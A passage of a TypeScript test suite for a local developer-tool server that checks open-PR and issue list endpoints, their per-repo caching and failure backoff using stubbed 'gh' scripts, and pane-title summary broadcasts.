    title: "Worktrees panel: open-PR list",
    url: "https://github.com/o/r/pull/151",
    author: { login: "epilande" },
    isDraft: false,
    reviewDecision: "APPROVED",
    statusCheckRollup: [
      { __typename: "CheckRun", status: "COMPLETED", conclusion: "SUCCESS" },
    ],
    headRefName: "feat/pr-list-panel",
    headRefOid: "sha-151",
  };

  function makeRepo(): string {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-prs-"));
    const repo = join(root, "repo");
    mkdirSync(repo, { recursive: true });
    runFixtureGit(root, "init", "--initial-branch=main", repo);
    writeFileSync(join(repo, "README.md"), "hi\n");
    runFixtureGit(repo, "add", "README.md");
    runFixtureGit(repo, "commit", "-m", "init");
    return repo;
  }

  /** A `gh` on PATH that answers `pr list` from `body`. */
  function withStubbedGh(body: unknown, exitCode = 0) {
    const bin = join(root, "bin");
    mkdirSync(bin, { recursive: true });
    writeFileSync(join(bin, "prs.json"), JSON.stringify(body));
    writeFileSync(
      join(bin, "gh"),
      `#!/bin/sh\ncat '${join(bin, "prs.json")}'\nexit ${exitCode}\n`,
      { mode: 0o755 },
    );
    const previous = process.env.PATH;
    process.env.PATH = `${bin}:${previous ?? ""}`;
    return () => {
      if (previous === undefined) delete process.env.PATH;
      else process.env.PATH = previous;
    };
  }

  async function listPRs(
    internals: ServerInternals,
    query: string,
  ): Promise<Response> {
    return internals.handleRequest(
      new Request(`http://127.0.0.1:2269/prs?${query}`),
    );
  }

  afterEach(() => {
    if (root) rmSync(root, { recursive: true, force: true });
  });

  it("serves repo-fact snapshots without waiting on GitHub and accepts on-demand refresh", async () => {
    const repo = makeRepo();
    const { server, internals } = createServer();
    let now = 0;
    const calls: string[] = [];
    const cache = new RepoFactsCache({
      roots: async () => [repo],
      headerPR: async () => true,
      now: () => now,
      local: async (root) => {
        calls.push(root);
        return { repoRoot: root, repoName: "repo", worktrees: [] };
      },
      prs: async () => ({ ok: false, error: "no login" }),
      issues: async () => ({ ok: false, error: "no login" }),
    });
    (server as unknown as { repoFacts: RepoFactsCache }).repoFacts = cache;
    const url = `http://127.0.0.1:2269/repo-facts?cwd=${encodeURIComponent(repo)}`;
    const response = await internals.handleRequest(new Request(url));
    expect(response.status).toBe(200);
    const first = (await response.json()) as { repos: { repoRoot: string }[] };
    expect(first.repos[0]?.repoRoot).toBe(repo);
    await cache.refresh([repo]);
    const settled = await internals.handleRequest(new Request(url));
    expect(
      ((await settled.json()) as { repos: unknown[] }).repos[0],
    ).toMatchObject({ worktrees: { value: { worktrees: [] } } });
    now = 3_000;
    await internals.handleRequest(
      new Request(url.replace("/repo-facts?", "/repo-facts/refresh?"), {
        method: "POST",
      }),
    );
    await cache.refresh([repo]);
    expect(calls).toEqual([repo, repo]);
    expect(cache.snapshot([repo])[0]?.prs).toBeUndefined();
  });

  it("resolves a polling caller's cwd once per git-info TTL", async () => {
    const repo = makeRepo();
    const { server, internals } = createServer();
    const target = server as unknown as {
      repoFacts: RepoFactsCache;
      resolveMainRepoRoot: (dir: string) => Promise<string | null>;
    };
    target.repoFacts = new RepoFactsCache({
      roots: async () => [],
      headerPR: async () => false,
      local: async (root) => ({
        repoRoot: root,
        repoName: "repo",
        worktrees: [],
      }),
      prs: async () => ({ ok: false, error: "no login" }),
      issues: async () => ({ ok: false, error: "no login" }),
    });
    const resolve = target.resolveMainRepoRoot.bind(server);
    let resolutions = 0;
    target.resolveMainRepoRoot = (dir) => {
      resolutions++;
      return resolve(dir);
    };
    const url = `http://127.0.0.1:2269/repo-facts?cwd=${encodeURIComponent(repo)}`;
    for (let i = 0; i < 3; i++) {
      const response = await internals.handleRequest(new Request(url));
      const body = (await response.json()) as { repos: { repoRoot: string }[] };
      expect(body.repos.map((r) => r.repoRoot)).toEqual([repo]);
    }
    expect(resolutions).toBe(1);
  });

  it("answers with the repo's open PRs, flattened", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh([LIST_ROW]);
    try {
      const res = await listPRs(internals, `repo=${encodeURIComponent(repo)}`);
      const body = (await res.json()) as PRListResponse;

      expect(res.status).toBe(200);
      expect(body.errors).toEqual([]);
      expect(body.repos).toHaveLength(1);
      expect(body.repos[0]?.repoName).toBe("repo");
      expect(body.repos[0]?.prs[0]).toMatchObject({
        number: 151,
        author: "epilande",
        reviewDecision: "APPROVED",
        ciStatus: "passing",
        headRefOid: "sha-151",
      });
    } finally {
      restore();
    }
  });

  // The same resolver `GET /worktrees` and the prune scan take, so all three
  // surfaces agree on scope — a repo one can see and another cannot is a
  // section attached to nothing.
  it("takes `repo` as a resolved filter and `cwd` as additive", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh([LIST_ROW]);
    try {
      const byCwd = await listPRs(internals, `cwd=${encodeURIComponent(repo)}`);
      expect(
        ((await byCwd.json()) as PRListResponse).repos[0]?.repoRoot,
      ).toContain("repo");

      // A directory that is not a repo scans nothing rather than falling back
      // to every repo.
      const nowhere = await listPRs(
        internals,
        `repo=${encodeURIComponent(root)}`,
      );
      expect(((await nowhere.json()) as PRListResponse).repos).toEqual([]);
    } finally {
      restore();
    }
  });

  // The distinction the module exists for: a repo that could not answer is
  // an ERROR row, never an empty PR list, and it costs only its own section.
  it("reports a repo's failure per repo, with a 200", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh({ message: "not authenticated" }, 1);
    try {
      const res = await listPRs(internals, `repo=${encodeURIComponent(repo)}`);
      const body = (await res.json()) as PRListResponse;

      expect(res.status).toBe(200);
      expect(body.repos).toEqual([]);
      expect(body.errors[0]?.repoName).toBe("repo");
      expect(body.errors[0]?.error).toContain("gh pr list exited 1");
    } finally {
      restore();
    }
  });

  // The TTL holds the ANSWER, not a timestamp: a hit has to reply without
  // touching gh at all, which is what makes a Tab rescope free.
  it("serves a repeat read from cache without running gh again", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh([LIST_ROW]);
    try {
      await listPRs(internals, `repo=${encodeURIComponent(repo)}`);
      // gh is gone now; a cache miss would surface as an error row.
      rmSync(join(root, "bin", "gh"));
      const res = await listPRs(internals, `repo=${encodeURIComponent(repo)}`);
      const body = (await res.json()) as PRListResponse;

      expect(body.errors).toEqual([]);
      expect(body.repos[0]?.prs[0]?.number).toBe(151);
    } finally {
      restore();
    }
  });
});

/**
 * The open-PR cache is a LOCK as well as a cache.
 *
 * A result-only cache is written on completion, so it can only deduplicate
 * calls that start after one finishes: a picker and a sidebar with the panel
 * open at once, a Tab rescope, a close and reopen on a cold or expired entry,
 * the panel's `r`, and any direct caller of the endpoint each spawned their
 * own `gh pr list`.
 *
 * `r` is here for completeness, not as the original motivation: it did not
 * exist when this was written, and now that it does it JOINS a live call like
 * any other caller. What it can still do is drive the RATE, which is why the
 * refresh bypass is gated on a fresh SUCCESS rather than on any fresh entry.
 */
describe("GET /prs caching", () => {
  let root: string;

  const ROW = {
    number: 151,
    title: "Worktrees panel: open-PR list",
    url: "https://github.com/o/r/pull/151",
    author: { login: "epilande" },
    isDraft: false,
    reviewDecision: null,
    statusCheckRollup: [],
    headRefName: "feat/pr-list-panel",
    headRefOid: "sha-151",
  };

  function makeRepo(): string {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-prs-cache-"));
    const repo = join(root, "repo");
    mkdirSync(repo, { recursive: true });
    runFixtureGit(root, "init", "--initial-branch=main", repo);
    writeFileSync(join(repo, "README.md"), "hi\n");
    runFixtureGit(repo, "add", "README.md");
    runFixtureGit(repo, "commit", "-m", "init");
    return repo;
  }

  /**
   * A `gh` that COUNTS its invocations in a file and can be made slow, so a
   * concurrent miss has a window to arrive in.
   */
  function withCountingGh(sleepSeconds = 0, exitCode = 0) {
    const bin = join(root, "bin");
    mkdirSync(bin, { recursive: true });
    writeFileSync(join(bin, "prs.json"), JSON.stringify([ROW]));
    writeFileSync(
      join(bin, "gh"),
      `#!/bin/sh\necho x >> '${join(bin, "calls")}'\nsleep ${sleepSeconds}\ncat '${join(bin, "prs.json")}'\nexit ${exitCode}\n`,
      { mode: 0o755 },
    );
    writeFileSync(join(bin, "calls"), "");
    const previous = process.env.PATH;
    process.env.PATH = `${bin}:${previous ?? ""}`;
    return {
      calls: () =>
        readFileSync(join(bin, "calls"), "utf8").split("\n").filter(Boolean)
          .length,
      restore: () => {
        if (previous === undefined) delete process.env.PATH;
        else process.env.PATH = previous;
      },
    };
  }

  async function listPRs(
    internals: ServerInternals,
    repo: string,
  ): Promise<PRListResponse> {
    const res = await internals.handleRequest(
      new Request(`http://127.0.0.1:2269/prs?repo=${encodeURIComponent(repo)}`),
    );
    return (await res.json()) as PRListResponse;
  }

  afterEach(() => {
    if (root) rmSync(root, { recursive: true, force: true });
  });

  it("shares one gh invocation across concurrent misses for a repo", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withCountingGh(1);
    try {
      // Four requests in flight at once, all missing. Without the in-flight
      // entry each starts its own `gh pr list`.
      const answers = await Promise.all(
        [0, 1, 2, 3].map(() => listPRs(internals, repo)),
      );

      expect(gh.calls()).toBe(1);
      for (const body of answers) {
        expect(body.errors).toEqual([]);
        expect(body.repos[0]?.prs[0]?.number).toBe(151);
      }
    } finally {
      gh.restore();
    }
  }, 20_000);

  // The write-ordering hazard is removed rather than guarded: two calls for
  // one repo can no longer overlap, so a slow one cannot land after a fast
  // one and stamp its stale answer fresh.
  it("never has two calls in flight for the same repo", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withCountingGh(1);
    try {
      const first = listPRs(internals, repo);
      // POLLED, not slept on. The entry appears after the handler's own
      // awaits (session enrichment, repo resolution), and a fixed delay tuned
      // to that is a flake waiting for a loaded machine. `gh` sleeps a second,
      // so there is a wide window to catch the entry unsettled in.
      let inFlight: { done: unknown }[] = [];
      for (let i = 0; i < 100 && inFlight.length === 0; i++) {
        await new Promise((resolve) => setTimeout(resolve, 5));
        // Read by iteration, not by key: the cache is keyed on the root git
        // resolves, which need not be the spelling this test passed in.
        inFlight = [...internals.prListCache.entries.values()];
      }
      expect(inFlight).toHaveLength(1);
      expect(inFlight[0]?.done).toBeNull();

      // Arriving mid-flight, it must join rather than start a second `gh`.
      const second = listPRs(internals, repo);
      await Promise.all([first, second]);
      expect(gh.calls()).toBe(1);
      expect(
        [...internals.prListCache.entries.values()][0]?.done,
      ).not.toBeNull();
    } finally {
      gh.restore();
    }
  }, 20_000);

  // A failure is held for a SHORT window, deliberately inverted from
  // `pr-resolver`'s backoff: the reader is looking at the error and fixing
  // it, and their next open of the panel is the retry.
  it("holds a failure for less time than a success", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withCountingGh(0, 1);
    try {
      expect((await listPRs(internals, repo)).errors).toHaveLength(1);
      expect(gh.calls()).toBe(1);

      // Inside the failure TTL: served from cache, no second `gh`.
      await listPRs(internals, repo);
      expect(gh.calls()).toBe(1);

      // Rewound past the FAILURE ttl but well inside the SUCCESS one. A
      // cache that used one TTL for both would still be serving this.
      const entry = internals.prListCache.entries.get(repo);
      expect(entry?.done).not.toBeNull();
      entry!.done!.at = Date.now() - 30_000;
      await listPRs(internals, repo);
      expect(gh.calls()).toBe(2);
    } finally {
      gh.restore();
    }
  }, 20_000);

  // An explicit user refresh must actually refresh: the whole reason the
  // panel has a refresh key is that a PR merges on GitHub with nothing local
  // to show for it, and a 60s cache would make the key a lie.
  it("skips a fresh cache entry for an explicit refresh", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withCountingGh();
    try {
      await listPRs(internals, repo);
      expect(gh.calls()).toBe(1);

      // Inside the TTL: an ordinary read is still served from cache.
      await listPRs(internals, repo);
      expect(gh.calls()).toBe(1);

      const res = await internals.handleRequest(
        new Request(
          `http://127.0.0.1:2269/prs?repo=${encodeURIComponent(repo)}&refresh=1`,
        ),
      );
      expect(res.status).toBe(200);
      expect(gh.calls()).toBe(2);
    } finally {
      gh.restore();
    }
  }, 20_000);

  // The bypass is for a SUCCESS going stale on its own. A failure has no such
  // argument, and the backoff exists so a rapid reopen does not re-spawn a
  // doomed `gh` — which key-repeat on `r` would otherwise do, once per press.
  it("does not let a refresh defeat the failure backoff", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withCountingGh(0, 1);
    try {
      expect((await listPRs(internals, repo)).errors).toHaveLength(1);
      expect(gh.calls()).toBe(1);

      for (let i = 0; i < 4; i++) {
        const res = await internals.handleRequest(
          new Request(
            `http://127.0.0.1:2269/prs?repo=${encodeURIComponent(repo)}&refresh=1`,
          ),
        );
        expect(res.status).toBe(200);
      }
      // Still one: the backoff holds against every one of them.
      expect(gh.calls()).toBe(1);

      // And it is a BACKOFF, not a lockout: past the failure TTL a refresh
      // retries like any other read.
      const entry = [...internals.prListCache.entries.values()][0];
      entry!.done!.at = Date.now() - 30_000;
      await listPRs(internals, repo);
      expect(gh.calls()).toBe(2);
    } finally {
      gh.restore();
    }
  }, 20_000);

  // The lock is a property of the entry, not of the TTL, so a refresh cannot
  // be used to start a second `gh` alongside a live one.
  it("still joins a live call rather than racing it", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withCountingGh(1);
    try {
      const first = listPRs(internals, repo);
      let inFlight: { done: unknown }[] = [];
      for (let i = 0; i < 100 && inFlight.length === 0; i++) {
        await new Promise((resolve) => setTimeout(resolve, 5));
        inFlight = [...internals.prListCache.entries.values()];
      }
      expect(inFlight[0]?.done).toBeNull();

      const refreshed = internals.handleRequest(
        new Request(
          `http://127.0.0.1:2269/prs?repo=${encodeURIComponent(repo)}&refresh=1`,
        ),
      );
      await Promise.all([first, refreshed]);
      expect(gh.calls()).toBe(1);
    } finally {
      gh.restore();
    }
  }, 20_000);

  it("holds a success across the window a failure would have expired in", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withCountingGh();
    try {
      await listPRs(internals, repo);
      expect(gh.calls()).toBe(1);

      const entry = internals.prListCache.entries.get(repo);
      entry!.done!.at = Date.now() - 30_000;
      await listPRs(internals, repo);
      // Still one: 30s is past the 15s failure TTL and inside the 60s
      // success one.
      expect(gh.calls()).toBe(1);
    } finally {
      gh.restore();
    }
  }, 20_000);
});

/**
 * `GET /issues`, the sibling of `GET /prs`, tested for what is genuinely its
 * own rather than for what it inherits.
 *
 * The cache DISCIPLINE (join an in-flight call, the refresh bypass, the two
 * TTLs, the drop on an unforeseen throw) is unit-tested once on
 * `RepoAnswerCache` and is not re-tested per endpoint. What is tested here is
 * everything that could still be wired up wrongly: the scoping, the per-repo
 * failure, and the fact that the two lists hold SEPARATE caches, which is the
 * one claim no unit test on a single cache instance can make.
 */
describe("GET /issues", () => {
  let root: string;

  const ISSUE_ROW = {
    number: 151,
    title: "Open-PR list in the Worktrees panel",
    url: "https://github.com/o/r/issues/151",
    author: { login: "epilande" },
    labels: [{ name: "enhancement" }],
  };

  function makeRepo(): string {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-issues-"));
    const repo = join(root, "repo");
    mkdirSync(repo, { recursive: true });
    runFixtureGit(root, "init", "--initial-branch=main", repo);
    writeFileSync(join(repo, "README.md"), "hi\n");
    runFixtureGit(repo, "add", "README.md");
    runFixtureGit(repo, "commit", "-m", "init");
    return repo;
  }

  /** A `gh` on PATH that answers `issue list` from `body`. */
  function withStubbedGh(body: unknown, exitCode = 0) {
    const bin = join(root, "bin");
    mkdirSync(bin, { recursive: true });
    writeFileSync(join(bin, "issues.json"), JSON.stringify(body));
    writeFileSync(
      join(bin, "gh"),
      `#!/bin/sh\ncat '${join(bin, "issues.json")}'\nexit ${exitCode}\n`,
      { mode: 0o755 },
    );
    const previous = process.env.PATH;
    process.env.PATH = `${bin}:${previous ?? ""}`;
    return () => {
      if (previous === undefined) delete process.env.PATH;
      else process.env.PATH = previous;
    };
  }

  /**
   * A `gh` that tells `pr list` from `issue list` and COUNTS each separately,
   * so the two caches can be shown not to be one.
   */
  function withSplitGh() {
    const bin = join(root, "bin");
    mkdirSync(bin, { recursive: true });
    writeFileSync(
      join(bin, "gh"),
      [
        "#!/bin/sh",
        `echo "$1" >> '${join(bin, "calls")}'`,
        'if [ "$1" = "issue" ]; then',
        `  cat '${join(bin, "issues.json")}'`,
        "else",
        `  cat '${join(bin, "prs.json")}'`,
        "fi",
      ].join("\n") + "\n",
      { mode: 0o755 },
    );
    writeFileSync(join(bin, "issues.json"), JSON.stringify([ISSUE_ROW]));
    writeFileSync(join(bin, "prs.json"), JSON.stringify([]));
    writeFileSync(join(bin, "calls"), "");
    const previous = process.env.PATH;
    process.env.PATH = `${bin}:${previous ?? ""}`;
    return {
      calls: (kind: string) =>
        readFileSync(join(bin, "calls"), "utf8")
          .split("\n")
          .filter((line) => line === kind).length,
      restore: () => {
        if (previous === undefined) delete process.env.PATH;
        else process.env.PATH = previous;
      },
    };
  }

  async function listIssues(
    internals: ServerInternals,
    query: string,
  ): Promise<Response> {
    return internals.handleRequest(
      new Request(`http://127.0.0.1:2269/issues?${query}`),
    );
  }

  afterEach(() => {
    if (root) rmSync(root, { recursive: true, force: true });
  });

  it("answers with the repo's open issues, flattened", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh([ISSUE_ROW]);
    try {
      const res = await listIssues(
        internals,
        `repo=${encodeURIComponent(repo)}`,
      );
      const body = (await res.json()) as IssueListResponse;

      expect(res.status).toBe(200);
      expect(body.errors).toEqual([]);
      expect(body.repos).toHaveLength(1);
      expect(body.repos[0]?.repoName).toBe("repo");
      expect(body.repos[0]?.issues[0]).toMatchObject({
        number: 151,
        author: "epilande",
        labels: ["enhancement"],
      });
    } finally {
      restore();
    }
  });

  // The same resolver `GET /prs`, `GET /worktrees` and the prune scan take:
  // the picker draws PRs and issues as one surface, so a repo one endpoint
  // can see and the other cannot is a section attached to nothing.
  it("takes `repo` as a resolved filter and `cwd` as additive", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh([ISSUE_ROW]);
    try {
      const byCwd = await listIssues(
        internals,
        `cwd=${encodeURIComponent(repo)}`,
      );
      expect(
        ((await byCwd.json()) as IssueListResponse).repos[0]?.repoRoot,
      ).toContain("repo");

      const nowhere = await listIssues(
        internals,
        `repo=${encodeURIComponent(root)}`,
      );
      expect(((await nowhere.json()) as IssueListResponse).repos).toEqual([]);
    } finally {
      restore();
    }
  });

  // A repo with issues DISABLED fails this call while its PRs still answer.
  // Drawing that as an empty list would be a lie about the repo.
  it("reports a repo's failure per repo, with a 200", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh({ message: "not authenticated" }, 1);
    try {
      const res = await listIssues(
        internals,
        `repo=${encodeURIComponent(repo)}`,
      );
      const body = (await res.json()) as IssueListResponse;

      expect(res.status).toBe(200);
      expect(body.repos).toEqual([]);
      expect(body.errors[0]?.repoName).toBe("repo");
      expect(body.errors[0]?.error).toContain("gh issue list exited 1");
    } finally {
      restore();
    }
  });

  it("serves a repeat read from cache without running gh again", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const restore = withStubbedGh([ISSUE_ROW]);
    try {
      await listIssues(internals, `repo=${encodeURIComponent(repo)}`);
      // gh is gone now; a cache miss would surface as an error row.
      rmSync(join(root, "bin", "gh"));
      const res = await listIssues(
        internals,
        `repo=${encodeURIComponent(repo)}`,
      );
      const body = (await res.json()) as IssueListResponse;

      expect(body.errors).toEqual([]);
      expect(body.repos[0]?.issues[0]?.number).toBe(151);
    } finally {
      restore();
    }
  });

  /**
   * The two lists hold separate caches, and that is why they are separate
   * endpoints: a refresh of one must not evict or re-spawn the other. A
   * shared cache keyed only by repo root would make either of these
   * assertions fail — one list would serve the other's answer, or one
   * refresh would cost two `gh` calls.
   */
  it("caches issues independently of PRs", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const gh = withSplitGh();
    const query = `repo=${encodeURIComponent(repo)}`;
    try {
      await listIssues(internals, query);
      await internals.handleRequest(
        new Request(`http://127.0.0.1:2269/prs?${query}`),
      );
      expect(gh.calls("issue")).toBe(1);
      expect(gh.calls("pr")).toBe(1);

      // Refreshing PRs bypasses the PR cache and leaves the issue cache alone.
      await internals.handleRequest(
        new Request(`http://127.0.0.1:2269/prs?${query}&refresh=1`),
      );
      expect(gh.calls("pr")).toBe(2);
      expect(gh.calls("issue")).toBe(1);

      // And the reverse.
      await listIssues(internals, `${query}&refresh=1`);
      expect(gh.calls("issue")).toBe(2);
      expect(gh.calls("pr")).toBe(2);

      // The answers did not cross wires either.
      const issues = (await (
        await listIssues(internals, query)
      ).json()) as IssueListResponse;
      expect(issues.repos[0]?.issues[0]?.number).toBe(151);
    } finally {
      gh.restore();
    }
  });
});

/**
 * The agent's pane-title summary is enrichment: it is read off the pane cache
 * in `enrichSession` and never lands on `Session`, so no tracked-field
 * comparison in `SessionManager` can see it move. Without this pass a
 * long-lived sidebar holds the previous turn's summary on an otherwise idle
 * row (issue #183, carried over from the #159 review).
 */
describe("syncPaneSummaries", () => {
  async function setup(paneTitle: string | null) {
    const manager = new SessionManager();
    const cache = new Map<string, TmuxPane>();
    cache.set(
      "%1",
      fakePane({ paneId: "%1", paneTitle, currentPath: "/Users/test/proj" }),
    );
    manager.createPaneTrackedSession({
      agentType: "claude",
      paneId: "%1",
      cwd: "/Users/test/proj",
      pid: 42,
    });
    // Seed the row before subscribing so no async created event can leak into this pass.
    const { server, internals } = createServer(manager, cache);
    internals.visibleSessions.add("claude_pane1");
    // `syncPaneSummaries` early-returns with nobody listening, so the whole
    // describe needs one connected client. The stub below replaces
    // `broadcastEvent`, so this controller never actually receives anything.
    internals.sseClients.set("client-0", {
      id: "client-0",
      controller: { enqueue() {} },
    });

    const events: SSEEvent[] = [];
    internals.broadcastEvent = (event: SSEEvent) => {
      events.push(event);
    };
    const setTitle = (next: string | null) => {
      cache.set(
        "%1",
        fakePane({
          paneId: "%1",
          paneTitle: next,
          currentPath: "/Users/test/proj",
        }),
      );
    };
    return { server, events, setTitle, manager, internals };
  }

  const drain = () => new Promise((r) => setTimeout(r, 50));

  /**
   * Let the void-ed `rebroadcastSession` promises settle. It enriches before
   * it broadcasts, and enrichment reads git, so a bare microtask tick is not
   * enough; poll for the expected count and fall through on the deadline so a
   * "stays quiet" assertion still gets to fail loudly.
   */
  async function settle(events: SSEEvent[], expected = 0): Promise<void> {
    const deadline = Date.now() + 2000;
    while (events.length < expected && Date.now() < deadline) {
      await new Promise((r) => setTimeout(r, 10));
    }
    await drain();
  }

  it("records the first reading without broadcasting", async () => {
    // The `init` or `session_created` that made the row visible already
    // carried its current title.
    const { server, events } = await setup("✳ Wire up the summary column");
    server.syncPaneSummaries();
    await settle(events);
    expect(events).toHaveLength(0);
  });

  it("broadcasts when the summary changes", async () => {
    const { server, events, setTitle } = await setup(
      "✳ Wire up the summary column",
    );
    server.syncPaneSummaries();
    setTitle("✳ Fix the scroll math");
    server.syncPaneSummaries();
    await settle(events, 1);

    expect(events).toHaveLength(1);
    expect(events[0].type).toBe("session_updated");
  });

  it("broadcasts once when the status and the title change together", async () => {
    // The common turn end: the reconciler moves the session to idle AND the
    // agent rewrote its title. Both halves of one scan, so the row must
    // update once. `recordBroadcast` is what makes the event's own send
    // count as having told the clients.
    //
    // Nothing is awaited between the update and the sync: that is the whole
    // point. A recording that waited for the enrich (which reads git, and a
    // cold cache means a `git` spawn) would land after this sync and
    // broadcast twice.
    const { server, events, setTitle, manager } = await setup(
      "✳ Wire up the summary column",
    );
    server.syncPaneSummaries();
    await settle(events);

    setTitle("✳ Fix the scroll math");
    manager.updateSession("claude_pane1", { status: "working" });
    server.syncPaneSummaries();
    await settle(events, 1);

    expect(events).toHaveLength(1);
    expect(events[0].type).toBe("session_updated");
  });

  it("broadcasts a title-only change on an idle row exactly once", async () => {
    // No session event of its own, so the scan's sync is the only thing that
    // will say it; and it says it once, not on every tick afterwards.
    const { server, events, setTitle } = await setup(
      "✳ Wire up the summary column",
    );
    server.syncPaneSummaries();
    setTitle("✳ Fix the scroll math");
    server.syncPaneSummaries();
    await settle(events, 1);
    server.syncPaneSummaries();
    server.syncPaneSummaries();
    await settle(events);

    expect(events).toHaveLength(1);
    expect(events[0].type).toBe("session_updated");
  });

  it("stays quiet while only the spinner frame turns", async () => {
    // codex and omp rewrite the title on every frame. Comparing the raw
    // string would broadcast the whole roster on every scan tick.
    const { server, events, setTitle } = await setup(
      "⠂ Wire up the summary column",
    );
    server.syncPaneSummaries();
    for (const glyph of ["⠄", "⡀", "⢀", "⠠", "✳"]) {
      setTitle(`${glyph} Wire up the summary column`);
      server.syncPaneSummaries();
    }
    await settle(events);

    expect(events).toHaveLength(0);
  });

  it("stays quiet for an agent that writes no summary", async () => {
    const manager = new SessionManager();
    const cache = new Map<string, TmuxPane>();
    const pane = (title: string) =>
      fakePane({ paneId: "%1", paneTitle: title, currentPath: "/tmp/proj" });
    cache.set("%1", pane("probe-codex-x7"));
    manager.createPaneTrackedSession({
      agentType: "codex",
      paneId: "%1",
      cwd: "/tmp/proj",
      pid: 42,
    });
    // Seed the row before subscribing so no async created event can leak into this pass.
    const { server, internals } = createServer(manager, cache);
    internals.visibleSessions.add("codex_pane1");
    const events: SSEEvent[] = [];
    internals.broadcastEvent = (event: SSEEvent) => {
      events.push(event);
    };

    server.syncPaneSummaries();
    cache.set("%1", pane("⠏ probe-codex-x7"));
    server.syncPaneSummaries();
    await settle(events);

    expect(events).toHaveLength(0);
  });

  it("broadcasts when a summary disappears", async () => {
    const { server, events, setTitle } = await setup(
      "✳ Wire up the summary column",
    );
    server.syncPaneSummaries();
    setTitle("✳ Claude Code");
    server.syncPaneSummaries();
    await settle(events, 1);

    expect(events).toHaveLength(1);
  });

  it("ignores sessions the clients cannot see", async () => {
    const manager = new SessionManager();
    const cache = new Map<string, TmuxPane>();
    cache.set("%1", fakePane({ paneId: "%1", paneTitle: "✳ One" }));
    manager.createPaneTrackedSession({
      agentType: "claude",
      paneId: "%1",
      cwd: "/Users/test/proj",
      pid: 42,
    });
    // Seed the row before subscribing so no async created event can leak into this pass.
    const { server, internals } = createServer(manager, cache);
    const events: SSEEvent[] = [];
    internals.broadcastEvent = (event: SSEEvent) => {
      events.push(event);
    };
    // Without a client the sync early-returns and this would pass for the
    // wrong reason: the visibility filter is what it is here to test.
    internals.sseClients.set("client-0", {
      id: "client-0",
      controller: { enqueue() {} },
    });
    expect(internals.visibleSessions.has("claude_pane1")).toBe(false);

    server.syncPaneSummaries();
    cache.set("%1", fakePane({ paneId: "%1", paneTitle: "✳ Two" }));
    server.syncPaneSummaries();
    await settle(events);

    expect(events).toHaveLength(0);
  });

  it("does no work at all with no SSE client connected", async () => {
    // The daemon's usual state, and the same gate `broadcastEvent` already
    // has one step later.
    const { server, events, setTitle, internals } = await setup("✳ One");
    server.syncPaneSummaries();
    internals.sseClients.clear();

    setTitle("✳ Two");
    server.syncPaneSummaries();
    setTitle("✳ Three");
    server.syncPaneSummaries();
    await settle(events);
    expect(events).toHaveLength(0);
    // Skipping the bookkeeping is the point, not a compromise: the recorded
    // value still says "✳ One", so the next sync that HAS someone to tell
    // ships the whole accumulated change in one broadcast.
    expect(internals.lastPaneSummary.get("claude_pane1")).toBe("One");

    internals.sseClients.set("client-0", {
      id: "client-0",
      controller: { enqueue() {} },
    });
    server.syncPaneSummaries();
    await settle(events, 1);
    expect(events).toHaveLength(1);
    expect(internals.lastPaneSummary.get("claude_pane1")).toBe("Three");
  });
});
